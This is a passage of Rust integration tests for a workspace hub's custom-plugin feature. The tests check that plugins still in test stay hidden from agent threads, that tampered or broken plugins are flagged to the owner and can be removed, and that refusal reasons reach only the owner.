        std::fs::write(folder.join("custom_plugins.json"), json!({ "version": 1, "plugins": [one(WEATHERDESK, studio), one(UNPLACED, "not a machine")] }).to_string()).unwrap();
        hub.start_again();
    };
    let mut w = World::open_with("integrations-own-plugins-broken", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop, broken).await;
    let studio = w.studio_id.clone();
    let listed = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone();
    assert!(listed.as_array().is_some_and(|rows| rows.len() == 2 && rows.iter().all(|row| row["state"] == "error")), "the owner is shown both: {listed}");
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));

    let connect = |id: &str| json!({ "integration_id": id, "default_node": studio });
    let named = |id: &str| json!({ "plugin": id });
    let absent = w.refused("integration_connect", connect(MISSING)).await;
    for id in [WEATHERDESK, UNPLACED] {
        assert_eq!(w.refused("integration_connect", connect(id)).await.replace(id, MISSING), absent);
    }
    let (approve, remove) = (w.refused("integration_plugin_approve", named(MISSING)).await, w.refused("integration_plugin_remove", named(MISSING)).await);
    // Its machine seen: said to be broken, so it can be put right.
    let why = w.refused("integration_plugin_approve", named(WEATHERDESK)).await;
    assert!(why.contains("no longer passes its checks"), "{why}");
    // Its machine not known: none.
    assert_eq!(w.refused("integration_plugin_approve", named(UNPLACED)).await.replace(UNPLACED, MISSING), approve);
    assert_eq!(w.refused("integration_plugin_remove", named(UNPLACED)).await.replace(UNPLACED, MISSING), remove);

    // Its machine kept for sealed work: none.
    let places = w.client.get("rows", json!({ "kind": "place" }));
    let place = places.as_array().unwrap().iter().find(|row| row["row"]["node"] == studio.as_str()).unwrap_or_else(|| panic!("the studio's place: {places}"))["row"]["id"].clone();
    let sealed = w.client.created("compartment.create", json!({ "name": "Client A", "sealed": true }));
    let target = json!({ "kind": "place", "place": place });
    w.client.done("reach.set", json!({ "target": target, "reach": { "projects": { "kind": "compartments", "compartments": [sealed] }, "threads": { "kind": "none" } } }));
    assert_eq!(w.refused("integration_plugin_approve", named(WEATHERDESK)).await.replace(WEATHERDESK, MISSING), approve);
    assert_eq!(w.refused("integration_plugin_remove", named(WEATHERDESK)).await.replace(WEATHERDESK, MISSING), remove);
    assert_eq!(w.client.get("rows", json!({ "kind": "ask" })), json!([]), "nothing asked");

    // Seen again, its removal is asked for.
    w.client.done("reach.set", json!({ "target": target, "reach": {} }));
    let call = w.call("integration_plugin_remove", named(WEATHERDESK)).await;
    let said = w.result(&call).await;
    assert!(said.error.is_none() && said.content.contains("\"ask\""), "{said:?}");
}

/// A plugin whose program is another's is refused to the thread that asks for
/// it to be added, on the owner's direct word or his yes, without a word of
/// which plugin has it: one in test is never named to a thread. The owner's
/// own add names it, and so does the thread's once it is approved.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_add_a_thread_asked_for_never_names_the_plugin_its_program_is_taken_by() {
    const SECOND: &str = "com.example.seconddesk";
    const TAKEN: &str = "example is a program another of the owner's plugins looks for";
    let mut w = World::open("integrations-own-plugins-clash", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let mut second = own_plugin(SECOND);
    second["name"] = json!("Seconddesk");
    let add = json!({ "file": PLUGIN_FILE, "node": studio });
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let ids = |w: &World| -> Vec<String> {
        let listed = w.hub.client().get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone();
        listed.as_array().unwrap().iter().map(|row| row["id"].as_str().unwrap().to_owned()).collect()
    };
    let unnamed = |why: &str| {
        assert!(why.contains(TAKEN), "{why}");
        assert!(!why.contains("Weatherdesk") && !why.contains(WEATHERDESK), "the plugin in test is named: {why}");
    };
    let added = cmd(&w, "integration.plugin_add", add.clone());
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    added.await.unwrap().unwrap();

    // On his direct word: read as it is asked for, and again as it runs.
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(read_as(&second)).await;
    w.studio_answers(read_as(&second)).await;
    unnamed(&w.result(&call).await.error.expect("its program is taken"));
    assert_eq!(w.client.get("rows", json!({ "kind": "ask" })), json!([]), "run on his word, never asked");
    assert_eq!(ids(&w), [WEATHERDESK]);

    // On his yes.
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));
    let call = w.call("integration_plugin_add", add.clone()).await;
    w.studio_answers(read_as(&second)).await;
    let said = w.result(&call).await;
    assert_eq!(said.error, None, "{}", said.content);
    let answer: Value = serde_json::from_str(&said.content).unwrap();
    let ask = &answer["output"]["ask"];
    assert!(ask["id"].is_string() && !answer.to_string().contains("Weatherdesk") && !answer.to_string().contains(WEATHERDESK), "{answer}");
    let answered = cmd(&w, "ask.answer", json!({ "ask": ask["id"], "part": ask["parts"][0]["id"], "value": { "kind": "yes" } }));
    w.studio_answers(read_as(&second)).await;
    unnamed(&refusal(answered.await.unwrap().unwrap_err()));
    assert_eq!(ids(&w), [WEATHERDESK]);

    // The owner's own add says which.
    let added = cmd(&w, "integration.plugin_add", add.clone());
    w.studio_answers(read_as(&second)).await;
    let why = refusal(added.await.unwrap().unwrap_err());
    assert!(why.contains("example is a program Weatherdesk looks for"), "{why}");

    // Approved, it is one agents see: said by name as the thread asks.
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    let call = w.call("integration_plugin_add", add).await;
    w.studio_answers(read_as(&second)).await;
    let why = w.result(&call).await.error.expect("its program is taken");
    assert!(why.contains("example is a program Weatherdesk looks for"), "{why}");
}

/// A built-in that has the id of a plugin the owner kept from before it: that
/// plugin no longer passes its checks. A thread that connects the built-in is
/// told of the plugin only where it may see its machine; elsewhere it is
/// answered word for word as where none is kept. The owner is always told.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_built_in_with_a_broken_plugins_id_tells_a_thread_nothing_of_a_machine_it_may_not_see() {
    const BROKEN: &str = "no longer passes its checks";
    // On the studio, and on a machine that no longer reads as one.
    let (on_studio, unplaced) = ("aws", "docker");
    let broken = |hub: &mut HubProcess, _: &Path, studio: &str| {
        hub.stop();
        let one = |id: &str, node: &str| json!({ "id": id, "node": node, "file": PLUGIN_FILE, "state": "test", "from": "file", "manifest_sha256": "sha256:00", "manifest_json": own_plugin(id).to_string(), "added_at": 1 });
        let folder = hub.data.join("integrations");
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::write(folder.join("custom_plugins.json"), json!({ "version": 1, "plugins": [one(on_studio, studio), one(unplaced, "not a machine")] }).to_string()).unwrap();
        hub.start_again();
    };
    let mut w = World::open_with("integrations-own-plugins-shadowed", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop, broken).await;
    let studio = w.studio_id.clone();
    let listed = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone();
    assert!(listed.as_array().is_some_and(|rows| rows.len() == 2 && rows.iter().all(|row| row["state"] == "error")), "both are broken: {listed}");
    let connect = |id: &str| json!({ "integration_id": id });
    let connected = |w: &mut World| -> Vec<String> {
        let rows = w.client.get("rows", json!({ "kind": "integration_connection" }));
        rows.as_array().unwrap().iter().map(|row| row["row"]["integration_id"].as_str().unwrap().to_owned()).collect()
    };

    // Its machine seen: said to be broken, so it can be put right.
    let why = w.refused("integration_connect", connect(on_studio)).await;
    assert!(why.contains(BROKEN), "{why}");
    assert_eq!(connected(&mut w), Vec::<String>::new());
    // Its machine not known: the built-in is connected on the owner's direct
    // word, as one no plugin was ever kept under is.
    let mut answers = Vec::new();
    for id in [unplaced, "github"] {
        let call = w.call("integration_connect", connect(id)).await;
        let said = w.result(&call).await;
        assert_eq!(said.error, None, "{id}: {}", said.content);
        assert!(!said.content.contains(BROKEN), "{id}: {}", said.content);
        let answer: Value = serde_json::from_str(&said.content).unwrap();
        assert!(answer["output"].get("ask").is_none(), "{id}: run on his word: {answer}");
        answers.push(answer["output"]["kind"].clone());
        assert!(connected(&mut w).iter().any(|one| one == id), "{id}");
    }
    assert_eq!(answers[0], answers[1], "told apart from one with no plugin kept");

    // Its machine kept for sealed work: asked of the owner as any is.
    let places = w.client.get("rows", json!({ "kind": "place" }));
    let place = places.as_array().unwrap().iter().find(|row| row["row"]["node"] == studio.as_str()).unwrap_or_else(|| panic!("the studio's place: {places}"))["row"]["id"].clone();
    let sealed = w.client.created("compartment.create", json!({ "name": "Client A", "sealed": true }));
    let target = json!({ "kind": "place", "place": place });
    w.client.done("reach.set", json!({ "target": target, "reach": { "projects": { "kind": "compartments", "compartments": [sealed] }, "threads": { "kind": "none" } } }));
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));
    let mut asked = Vec::new();
    for kept in [true, false] {
        let call = w.call("integration_connect", connect(on_studio)).await;
        let said = w.result(&call).await;
        assert_eq!(said.error, None, "{}", said.content);
        let answer: Value = serde_json::from_str(&said.content).unwrap();
        let id = answer["output"]["ask"]["id"].as_str().unwrap_or_else(|| panic!("asked of the owner: {answer}")).to_owned();
        let ask = w.client.ask_row(&id);
        asked.push((id.clone(), ask["title"].clone(), ask["parts"].clone()));
        let part = ask["parts"][0]["id"].clone();
        if kept {
            // His yes is refused in words that say what to put right; then
            // the plugin is gone, and the thread asks once more.
            let why = refusal(w.client.cmd("ask.answer", json!({ "ask": id, "part": part, "value": { "kind": "yes" } })).unwrap_err());
            assert!(why.contains(BROKEN), "{why}");
            // Spent, and the thread is told nothing of why.
            let given = w.client.ask_row(&id)["parts"][0]["answer"].clone();
            assert!(given["used"].is_number(), "the yes was not spent: {given}");
            let row = w.client.get("row", json!({ "kind": "thread", "id": w.thread }))["row"].to_string();
            assert!(!given.to_string().contains(BROKEN) && !row.contains(BROKEN), "the thread was told why: {given} {row}");
            w.client.done("integration.plugin_remove", json!({ "plugin": on_studio }));
        } else {
            w.client.done("ask.answer", json!({ "ask": id, "part": part, "value": { "kind": "yes" } }));
        }
        assert_eq!(connected(&mut w).iter().any(|one| one == on_studio), !kept);
    }
    assert_ne!(asked[0].0, asked[1].0, "asked twice");
    assert_eq!((&asked[0].1, &asked[0].2), (&asked[1].1, &asked[1].2), "told apart from one with no plugin kept");
}

/// The owner's yes to such a built-in is refused, and why is told the owner
/// alone: never the thread that asked, the notices every open thread lists,
/// nor the owner's assistant, though it gave the yes. The yes is spent, so
/// a later start connects nothing once the plugin is gone; one the hub was
/// stopped in the middle of says no more as it is finished.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_refused_yes_to_a_built_in_with_a_broken_plugins_id_is_spent_and_told_the_owner_alone() {
    use pill_hub::{Config, Hub, ManualClock};
    use pill_proto::{Actor, Ask, Command, Envelope, MemberId, Thread};
    const T0: i64 = 1_900_000_000_000;
    const ID: &str = "docker";
    /// What only the refusal's own words say.
    const LEAKS: [&str; 2] = ["passes its checks", "remove it, then add it again"];
    /// An ask as it is kept, and all its thread was told: its queued
    /// messages, and the ask's answers and updates.
    async fn kept(hub: &Hub, thread: &str, ask: &str) -> (Ask, String) {
        let (thread, ask) = (thread.to_owned(), ask.to_owned());
        hub.record
            .read(move |store| {
                let queued = store.find::<Thread>(&thread)?.expect("the thread").queued;
                let ask = store.find::<Ask>(&ask)?.expect("the ask");
                let told = json!([queued, ask.parts.iter().map(|part| &part.answer).collect::<Vec<_>>(), ask.updates]).to_string();
                Ok((ask, told))
            })
            .await
            .unwrap()
    }
    fn connected(client: &mut Client) -> bool {
        client.get("rows", json!({ "kind": "integration_connection" })).as_array().unwrap().iter().any(|row| row["row"]["integration_id"] == ID)
    }
    /// The Inbox's notices, as a thread lists them.
    fn notices(thread: &mut Client) -> String {
        let listed = thread.ask(json!({ "do": "read", "name": "record.rows", "args": { "collection": "notices" } }));
        assert_eq!(listed["ok"], true, "{listed}");
        listed.to_string()
    }

    let scratch = Scratch::new("integrations-own-plugins-refused-yes");
    let data = scratch.dir.join("hub");
    let folder = data.join("integrations");
    std::fs::create_dir_all(&folder).unwrap();
    let broken = json!({ "id": ID, "node": "not a machine", "file": PLUGIN_FILE, "state": "test", "from": "file", "manifest_sha256": "sha256:00", "manifest_json": own_plugin(ID).to_string(), "added_at": 1 });
    std::fs::write(folder.join(pill_hub::custom_plugins::FILE), json!({ "version": 1, "plugins": [broken] }).to_string()).unwrap();
    let clock = std::sync::Arc::new(ManualClock::at(T0));
    let config = Config::at(&data);
    let owner = pill_hub::record::init(&config.record_path(), "A workspace", "Its owner", clock.as_ref()).unwrap().to_string();
    let hub = Hub::start(config, clock).await.unwrap();
    let mut member = Client::connect(&hub.config.socket, json!({ "kind": "member", "member": owner, "key": hub.keys.local_key() }));
    member.harness("a-harness");
    member.done("channel.add", json!({ "name": "Line", "kind": "example", "assistant": true }));
    let workspace = member.get("row", json!({ "kind": "workspace", "id": pill_proto::WORKSPACE_KEY }));
    let assistant = workspace["row"]["assistant_thread"].as_str().unwrap_or_else(|| panic!("no assistant thread: {workspace}")).to_owned();
    let mut mine = connect_thread(&hub, &thread_id(&assistant), T0);
    let listed = member.get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone();
    assert!(listed.as_array().is_some_and(|rows| rows.len() == 1 && rows[0]["state"] == "error"), "it is broken: {listed}");

    // Each ask is a thread's of its own, so what one was told is its ask's.
    #[derive(Clone, Copy, Debug, PartialEq)]
    enum Yes {
        Owners,
        Assistants,
        /// The owner's, the hub stopped before it was finished.
        Interrupted,
    }
    let mut asks = Vec::new();
    for yes in [Yes::Owners, Yes::Assistants, Yes::Interrupted] {
        let thread = member.created("thread.create", json!({ "title": format!("Set up {yes:?}"), "harness": "a-harness" }));
        let mut worker = connect_thread(&hub, &thread_id(&thread), T0);
        let sent = worker.done("integration.connect", json!({ "integration_id": ID }));
        let raised = &sent["output"]["ask"];
        let ask = raised["id"].as_str().unwrap_or_else(|| panic!("{yes:?}: asked of the owner: {sent}")).to_owned();
        for leak in LEAKS {
            assert!(!sent.to_string().contains(leak), "{yes:?}: {sent}");
        }
        let answer = json!({ "ask": ask, "part": raised["parts"][0]["id"], "value": { "kind": "yes" } });
        let told = match yes {
            Yes::Owners => {
                let why = refusal(member.cmd("ask.answer", answer).expect_err("connected beside the broken plugin"));
                assert!(why.contains("no longer passes its checks") && why.contains("remove it, then add it again"), "the owner is told why: {why}");
                "could not be done: it was refused"
            }
            Yes::Assistants => {
                let why = mine.cmd("ask.answer", answer).expect_err("connected beside the broken plugin").to_string();
                assert!(why.contains("could not be done: it was refused; the member can try it again from Settings to see why"), "{why}");
                for leak in LEAKS {
                    assert!(!why.contains(leak), "the assistant was told {leak:?}: {why}");
                }
                assert!(notices(&mut worker).contains("could not be done: it was refused. Try it again from Settings to see why."), "the owner has a notice of it");
                "could not be done: it was refused"
            }
            Yes::Interrupted => {
                // The yes as the record holds it when the hub stops before
                // finishing it: said, not used.
                let command: Command = serde_json::from_value(json!({ "name": "ask.answer", "args": answer })).unwrap();
                let by = Actor::Member { member: MemberId::parse(&owner).unwrap() };
                hub.record.apply(Envelope::new(format!("left:{ask}"), by, command)).await.expect("the yes");
                assert!(kept(&hub, &thread, &ask).await.0.parts[0].answer.as_ref().is_some_and(|given| given.used.is_none()), "the premise: left unfinished");
                hub.way.finish_interrupted().await;
                assert!(notices(&mut worker).contains("could not be done after the hub restarted: it was refused. Try it again from Settings to see why."), "the owner has a notice of it");
                "was refused after a restart: it was refused"
            }
        };
        let (row, to_thread) = kept(&hub, &thread, &ask).await;
        assert!(row.parts[0].answer.as_ref().is_some_and(|given| given.used.is_some()), "{yes:?}: the yes was not spent: {to_thread}");
        assert!(to_thread.contains(told), "{yes:?}: the thread was not told: {to_thread}");
        for leak in LEAKS {
            assert!(!to_thread.contains(leak), "{yes:?}: the thread was told {leak:?}: {to_thread}");
        }
        assert!(!connected(&mut member), "{yes:?}");
        asks.push((yes, thread, ask, to_thread, worker));
    }

    // Started again, with the plugin still kept and then removed: nothing is
    // left to finish, nobody is told more, and nothing is connected.
    let listed = notices(&mut mine);
    for removed in [false, true] {
        if removed {
            member.done("integration.plugin_remove", json!({ "plugin": ID }));
        }
        assert!(hub.way.left_unfinished().await.is_empty(), "removed: {removed}");
        hub.way.finish_interrupted().await;
        assert!(!connected(&mut member), "removed: {removed}: connected on a yes refused before");
        for (yes, thread, ask, before, worker) in &mut asks {
            assert_eq!(&kept(&hub, thread, ask).await.1, before, "{yes:?}, removed: {removed}: told more");
            let listed = notices(worker);
            for leak in LEAKS {
                assert!(!listed.contains(leak), "{yes:?}, removed: {removed}: a notice says {leak:?}: {listed}");
            }
        }
    }
    assert_eq!(listed.matches("it was refused").count(), 2, "one for the assistant's yes, one for the interrupted: {listed}");

    // The premise of the last: with the plugin gone, a yes does connect it.
    member.done("integration.connect", json!({ "integration_id": ID }));
    assert!(connected(&mut member));
    drop((asks, mine, member));
    hub.stop().await;
}

/// A plugin still in test is the owner's alone: a setup tool or ask of a
/// thread's that names it by its id as an integration is answered word for
/// word as for an id nothing has, and asks nothing of any machine. Approved,
/// it is told of. Not so what is about the plugin itself, on a machine the
/// thread may see: its approval and its removal
/// ([`a_yes_to_a_plugin_holds_for_its_file_and_machine_alone`]), and an add of
/// a file of its id, refused as added already.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_plugin_in_test_is_no_integration_to_a_threads_setup_tools() {
    const HOSTED: &str = "com.example.hosteddesk";
    const MISSING: &str = "com.example.missing";
    let mut w = World::open("integrations-own-plugins-unseen", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    // A hosted server's, signed in to with an API key the hub keeps itself.
    let mut hosted: Value = serde_json::from_str(&std::fs::read_to_string(plugins().join("integrations").join("browser-use-cloud").join("pill-plugin.json")).unwrap()).unwrap();
    hosted["id"] = json!(HOSTED);
    hosted["name"] = json!("Hosteddesk");
    hosted["tier"] = json!("custom");
    hosted["publisher"] = json!("Example");
    hosted.as_object_mut().unwrap().remove("built_in");
    for manifest in [own_plugin(WEATHERDESK), hosted] {
        let mut client = w.hub.client();
        let add = json!({ "file": PLUGIN_FILE, "node": studio });
        let added = tokio::task::spawn_blocking(move || client.cmd("integration.plugin_add", add));
        w.studio_answers(read_as(&manifest)).await;
        added.await.unwrap().unwrap();
    }
    // The owner's own setup finds each.
    let refused = refusal(w.client.cmd("integration.profile_test", json!({ "integration_id": WEATHERDESK, "profile_id": "work" })).unwrap_err());
    assert!(refused.contains("Weatherdesk has no profile"), "{refused}");
    let refused = refusal(w.client.cmd("integration.profile_test", json!({ "integration_id": HOSTED, "profile_id": "work" })).unwrap_err());
    assert!(refused.contains("has no profile"), "{refused}");

    let calls = |id: &str| {
        [
            ("integration_profile_test", json!({ "integration_id": id })),
            ("integration_profile_test", json!({ "integration_id": id, "profile_id": "work" })),
            ("integration_owner_step", json!({ "integration_id": id, "node_id": studio, "step": "probe" })),
            ("integration_owner_step", json!({ "integration_id": id, "node_id": studio, "step": "open_privacy_pane" })),
            ("integration_owner_step_start", json!({ "integration_id": id, "node_id": studio, "step": "login" })),
            ("integration_extension_pair", json!({ "integration": id, "step": "poll" })),
            ("integration_remote_mcp_oauth_start", json!({ "integration_id": id, "profile_id": "work", "callback_origin": "https://hub.tail" })),
            ("integration_profile_secrets_status", json!({ "integration_id": id, "profile_id": "work" })),
            ("integration_install", json!({ "integration_id": id, "node_id": studio })),
            ("integration_profile_secret_set", json!({ "integration_id": id, "profile_id": "work", "field": "token" })),
            ("integration_profile_secret_clear", json!({ "integration_id": id, "profile_id": "work", "keys": ["token"] })),
            ("integration_profile_add", json!({ "integration_id": id, "name": "Work", "provider": "no-such-way" })),
            ("integration_connect", json!({ "integration_id": id })),
            ("integration_connect", json!({ "integration_id": id, "tier": "custom", "default_node": studio })),
            ("integration_request_access", json!({ "integration": id, "reason": "Read the weather" })),
            ("integration_request_access", json!({ "integration": id, "profile": "work", "tier": "admin", "reason": "Read the weather" })),
        ]
    };
    for (n, (tool, args)) in calls(MISSING).into_iter().enumerate() {
        let absent = w.refused(tool, args).await;
        for id in [WEATHERDESK, HOSTED] {
            let (_, args) = calls(id)[n].clone();
            let hidden = w.refused(tool, args.clone()).await;
            assert_eq!(hidden.replace(id, MISSING), absent, "{tool} {args}: told apart from one not there");
        }
    }
    let asks = w.client.get("rows", json!({ "kind": "ask" }));
    assert_eq!(asks, json!([]), "nothing asked");
    assert_eq!(w.client.get("rows", json!({ "kind": "integration_connection" })), json!([]), "nor connected, on the owner's word or not");

    // A profile of one is asked of the owner in the very words of one of an
    // id nothing has: what signing in to it takes is not in the ask, which
    // the thread may read.
    w.client.done("workspace.set_asks_first", json!({ "asks_first": "everything" }));
    let profile = |id: &str| json!({ "integration_id": id, "name": "Work" });
    let mut asked = Vec::new();
    for id in [MISSING, WEATHERDESK, HOSTED] {
        let call = w.call("integration_profile_add", profile(id)).await;
        let said = w.result(&call).await;
        assert_eq!(said.error, None, "{id}");
        let answer: Value = serde_json::from_str(&said.content).unwrap();
        let ask = w.client.ask_row(answer["output"]["ask"]["id"].as_str().unwrap_or_else(|| panic!("asked of the owner: {answer}")));
        assert!(!ask.to_string().contains("start_unchecked"), "{id}: {ask}");
        asked.push((ask["title"].to_string().replace(id, MISSING), ask["parts"].to_string().replace(id, MISSING)));
    }
    assert_eq!((&asked[1], &asked[2]), (&asked[0], &asked[0]), "told apart from one not there");
    assert!(tokio::time::timeout(Duration::from_millis(400), w.studio.until("an order", order_of)).await.is_err(), "the studio is asked nothing");

    // Approved, it is said to start unchecked, as it will.
    w.client.done("integration.plugin_approve", json!({ "plugin": HOSTED }));
    let call = w.call("integration_profile_add", profile(HOSTED)).await;
    let said = w.result(&call).await;
    let answer: Value = serde_json::from_str(&said.content).unwrap_or_else(|_| panic!("{said:?}"));
    let ask = w.client.ask_row(answer["output"]["ask"]["id"].as_str().unwrap_or_else(|| panic!("asked of the owner: {answer}")));
    assert!(ask.to_string().contains("\"start_unchecked\":true"), "{ask}");

    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    let said = w.refused("integration_profile_test", json!({ "integration_id": WEATHERDESK, "profile_id": "work" })).await;
    assert!(said.contains("Weatherdesk has no profile"), "approved, it is one: {said}");
}

/// A machine from before plugins of one's own is never sent a file to read:
/// told to update it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_from_before_plugins_of_ones_own_is_never_asked_to_read_one() {
    let mut w = World::open("integrations-own-plugins-old", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let refused = w.client.cmd("integration.plugin_check", json!({ "file": PLUGIN_FILE, "node": studio })).unwrap_err();
    let said = refusal(refused);
    assert!(said.contains("update pill.dev on that machine"), "{said}");
    let catalog = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
    assert_eq!(catalog["node_capabilities"][&studio]["custom_plugins"], json!(false));
}

/// Review 1 P2-1, P2-2: a plugin is never added over a connection of its id
/// left from before; an approve whose connection cannot be made (its machine
/// revoked) leaves it in test, still hidden from agents; and a kept plugin
/// that no longer passes its checks is shown as one, never approved, and
/// removed all the same.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_failed_approve_stays_in_test_and_a_broken_plugin_is_shown_and_removed() {
    let mut w = World::open("integrations-own-plugins-fail", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    let catalog = |w: &World| {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))
    };
    let connections_of = |w: &mut World, id: &str| -> Vec<Value> {
        let rows = w.client.get("rows", json!({ "kind": "integration_connection" }));
        rows.as_array().unwrap().iter().filter(|r| r["row"]["integration_id"] == id).map(|r| r["row"].clone()).collect()
    };

    // A connection of that id from before: never taken over.
    const STALE: &str = "com.example.stale";
    w.client.done("integration.connect", json!({ "integration_id": STALE, "default_node": studio }));
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own_plugin(STALE))).await;
    assert!(refusal(asked.await.unwrap().unwrap_err()).contains("disconnect the existing connection first"));
    assert_eq!(catalog(&w)["plugins"], json!([]));
    let stale = connections_of(&mut w, STALE)[0]["id"].as_str().unwrap().to_owned();
    w.client.done("integration.disconnect", json!({ "connection": stale }));
    // It had no profile: what it ran with none is wiped off its machine.
    let wipe = w.studio_answers(IntegrationResult::ProfileWiped { removed_secrets: false, removed_profile_dir: false, left: None }).await;
    assert_eq!(wipe.op, IntegrationOp::ProfileWipe { integration_id: STALE.into(), profile: "default".into() });

    // Added, then its machine revoked: approving cannot connect it, so it
    // stays in test and agents never see it.
    let asked = cmd(&w, "integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio }));
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    asked.await.unwrap().unwrap();
    w.client.done("node.revoke", json!({ "node": studio }));
    let refused = refusal(w.client.cmd("integration.plugin_approve", json!({ "plugin": WEATHERDESK })).unwrap_err());
    assert!(refused.contains("revoked"), "{refused}");
    let listed = catalog(&w);
    assert_eq!(listed["plugins"][0]["state"], "test", "{listed}");
    assert!(connections_of(&mut w, WEATHERDESK).is_empty());
    assert!(w.refused(EXEC_TOOL, json!({ "integration": WEATHERDESK, "args": ["deploys", "list"] })).await.contains("no integration"));
    let call = w.call("integration_catalog", json!({ "query": "weatherdesk" })).await;
    assert!(!w.result(&call).await.content.contains(WEATHERDESK));

    // Its kept copy changed behind the hub's back: shown to the owner as an
    // error, never approved, removed by its id.
    w.hub.stop();
    let kept = w.hub.data.join("integrations").join("custom_plugins.json");
    let mut file: Value = serde_json::from_slice(&std::fs::read(&kept).unwrap()).unwrap();
    file["plugins"][0]["manifest_sha256"] = json!("sha256:00");
    std::fs::write(&kept, file.to_string()).unwrap();
    w.hub.start_again();
    let listed = catalog(&w);
    assert_eq!((listed["plugins"][0]["id"].as_str(), listed["plugins"][0]["state"].as_str()), (Some(WEATHERDESK), Some("error")), "{listed}");
    assert!(listed["plugins"][0]["error"].as_str().is_some_and(|why| why.contains("hash")));
    assert!(refusal(w.client.cmd("integration.plugin_approve", json!({ "plugin": WEATHERDESK })).unwrap_err()).contains("no longer passes its checks"));
    // m1: never connected by hand (an agent's request takes the same
    // `kept_as` check; the restarted hub has no agent here to ask it).
    let refused = refusal(w.client.cmd("integration.connect", json!({ "integration_id": WEATHERDESK, "tier": "custom", "default_node": studio })).unwrap_err());
    assert!(refused.contains("no longer passes its checks"), "{refused}");
    let removed = w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
    assert_eq!(removed["output"], json!({ "kind": "integration_plugin_removed", "id": WEATHERDESK }));
    assert_eq!(catalog(&w)["plugins"], json!([]));
    let file: Value = serde_json::from_slice(&std::fs::read(&kept).unwrap()).unwrap();
    assert_eq!(file["plugins"], json!([]), "gone from what the hub keeps");
}

/// Review 1 Minor 3 (itm_01MAHF0EWYR3QZ1P1AVE5V7A02): a plugin approved
/// before a sign-in parameter was reserved, or before an authorization
/// address could carry no query, is no longer used once the hub is updated.
/// The hub starts, the owner sees it as an error that says why, no agent
/// finds or runs it, and it is removed with its connection and added again
/// once its file is put right.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_plugin_approved_before_its_sign_in_was_refused_is_an_error_until_it_is_added_again() {
    const QUERIED: &str = "com.example.queried";
    let signs_in = |id: &str, authorize_url: &str, params: Value| {
        let mut manifest = own_plugin(id);
        manifest["auth"] = json!({
            "flow": "oauth_pkce",
            "oauth": { "authorize_url": authorize_url, "token_url": "https://api.example.com/token", "client_id": "app", "token_env": "EXAMPLE_TOKEN", "extra_params": params },
            "test_args": ["auth", "status", "--json"]
        });
        manifest
    };
    let at = "https://api.example.com/authorize";
    let kept = |manifest: &Value, studio: &str| {
        let text = manifest.to_string();
        json!({ "id": manifest["id"], "node": studio, "file": PLUGIN_FILE, "state": "ok", "from": "file", "manifest_sha256": pill_hub::custom_plugins::sha256_of(&text), "manifest_json": text, "added_at": 1, "approved_at": 2 })
    };
    let before = |hub: &mut HubProcess, _: &Path, studio: &str| {
        // As the hub before this one left it: approved, and connected.
        hub.client().done("integration.connect", json!({ "integration_id": WEATHERDESK, "default_node": studio }));
        hub.stop();
        let folder = hub.data.join("integrations");
        std::fs::create_dir_all(&folder).unwrap();
        let mut queried = signs_in(QUERIED, &format!("{at}?audience=x"), json!({}));
        queried["binary_name"] = json!("queried");
        queried["runtime"]["command"] = json!("queried");
        let plugins = [kept(&signs_in(WEATHERDESK, at, json!({ "response_mode": "fragment" })), studio), kept(&queried, studio)];
        std::fs::write(folder.join(pill_hub::custom_plugins::FILE), json!({ "version": 1, "plugins": plugins }).to_string()).unwrap();
        hub.start_again();
    };
